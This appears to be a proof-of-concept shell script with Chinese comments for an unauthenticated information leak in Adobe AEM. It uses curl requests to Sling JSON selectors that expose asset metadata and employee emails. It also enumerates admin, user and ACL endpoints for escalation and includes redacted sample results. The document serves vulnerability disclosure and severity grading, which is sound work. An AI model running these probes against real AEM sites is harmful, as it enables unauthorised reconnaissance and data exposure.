# Adobe AEM/AEMaaCS —— DAM 资产节点 Sling JSON 序列化未授权读取
# 只用 GET，匿名，无任何凭据。TARGET 换成 assets.<domain>（AEM 发布层子域）

TARGET="https://assets.<domain>"
PATH_ONLY="/content/dam/<site>/<assets-subpath>/<asset>.<ext>"

# ---- 1) 一击定性：jcr:content 节点 ----
curl -sS --noproxy '*' -D - \
  "$TARGET$PATH_ONLY/jcr:content.json"
# 期望：HTTP 200 / content-type: application/json
# body 关键字段：
#   "jcr:primaryType":"dam:AssetContent"
#   "jcr:lastModifiedBy":"<internal.employee@corp-domain>"   <-- 内部员工邮箱
#   "dam:processingId":"<uuid>"                              <-- 处理流水线 ID
#   "dam:jobId":"<uuid>"
#   "dam:assetState":"processed"

# ---- 2) 递归整节点树（信息量最大）----
curl -sS --noproxy '*' \
  "$TARGET$PATH_ONLY/jcr:content.infinity.json" -o infinity.json
# 期望 200 / application/json，体量通常 10~20KB（renditions/*、metadata 子树全在里面）
grep -oE '"(jcr:lastModifiedBy|dam:processingId|dam:assetState|dam:sha1|autogen:description)"[^,]*' infinity.json | sort -u

# ---- 3) 元数据节点（sha1 / 尺寸 / XMP / AI 描述）----
curl -sS --noproxy '*' \
  "$TARGET$PATH_ONLY/jcr:content/metadata.json"
# 关注字段：dam:sha1、dam:MIMEtype、dam:Fileformat、tiff:ImageWidth、tiff:ImageLength、
#           photoshop:ColorMode、xmp:CreatorTool 等 xmp:*、autogen:title/subject/description、cq:tags

# ---- 4) 渲染清单（坐实 AEMaaCS 分发链：jcr:createdBy=sling-distribution-importer）----
curl -sS --noproxy '*' \
  "$TARGET$PATH_ONLY/jcr:content/renditions.json"

# ---- 5) 选择器 / 属性级枚举（本条新增）----
BASE="$TARGET$PATH_ONLY/jcr:content"
for s in \
  "metadata.2.json" \
  "metadata.tidy.json" \
  "jcr:primaryType.json" \
  "metadata/dam:sha1.json" \
  "metadata/autogen:title.json" ; do
  printf '%-32s ' "$s"
  curl -s -o /dev/null -w '%{http_code} %{size_download}\n' --noproxy '*' "$BASE/$s"
done
# 期望均 200（数字选择器=展开深度；tidy=格式化；属性 suffix=纯字段直出）
# 被白名单拒的（400）：.sling:resourceType.json / .native.json / .metadata.pretty.json

# ---- 6) 横向多资产验证（实例级配置问题）----
for a in bg-busca.png bra-logo.png logo-mobile.png seta.svg; do
  printf '%-24s ' "$a"
  curl -s -o /dev/null -w '%{http_code} %{size_download}\n' --noproxy '*' \
    "$TARGET$(dirname "$PATH_ONLY")/$a/jcr:content.json"
done

# ---- 7) 升级面穷尽（决定定级，全部预期 404/403 才可定 low；1s 间隔只读）----
for r in \
  "/bin/querybuilder.json?path=/content/dam&type=dam:Asset&p.limit=5" \
  "/bin/wcmcommand" \
  "/bin/security/authorizables.json" \
  "/crx/de/index.jsp" \
  "/home/users.infinity.json" \
  "/libs/settings/wcm/designs.infinity.json" \
  "/conf.infinity.json" \
  "/etc.json" \
  "/content.infinity.json" \
  "/content/dam.1.json" \
  "$PATH_ONLY.asset.json" \
  "$PATH_ONLY.dir.json" \
  "$PATH_ONLY/jcr:content/rep:policy.json" \
  "$PATH_ONLY/jcr:content/permissions.json" \
  "$PATH_ONLY/jcr:content/acl.json" \
  "/system/console/bundles.json" ; do
  printf '%-70s ' "$r"
  curl -s -o /dev/null -w '%{http_code} %{size_download}\n' --noproxy '*' "$TARGET$r"
  sleep 1
done
# 对照：/libs/granite/csrf/token.json -> 200 但 body 为 "{}"（发布层，无 token 可领）

# ---- 8) 定界对照：敏感树应不可读（否则严重度要上调）----
# 若 rep:policy / permissions / acl 任一 200，或 /bin/querybuilder 200 —— 立刻转写面路线，不要停留在 info-leak。

# ---- 本环境实测样例（已脱敏）----
# GET https://assets.<domain>/content/dam/<site>/assets/classic/home/images/bg-busca.png/jcr:content.json
#   -> HTTP/2 200, application/json;charset=utf-8, 893B
#      {"jcr:primaryType":"dam:AssetContent",...,"jcr:lastModifiedBy":"<REDACTED_EMPLOYEE_EMAIL>",
#       "dam:processingId":"<REDACTED_UUID>","dam:jobId":"<REDACTED_UUID>","dam:assetState":"processed",...}
# GET .../jcr:content.infinity.json    -> 200, 14172B 递归节点树
# GET .../jcr:content/metadata.json    -> 200, 1244B（dam:sha1 / tiff:ImageWidth=1436 / autogen:* / cq:tags）
# GET .../jcr:content/renditions.json  -> 200, 127B（jcr:createdBy=sling-distribution-importer）
# GET .../jcr:content/metadata/dam:sha1.json -> 200, 55B
# 3/3 资产稳定复现；/libs /etc /conf /bin/* /home/users /crx/de 同手法全 404，/system/console 403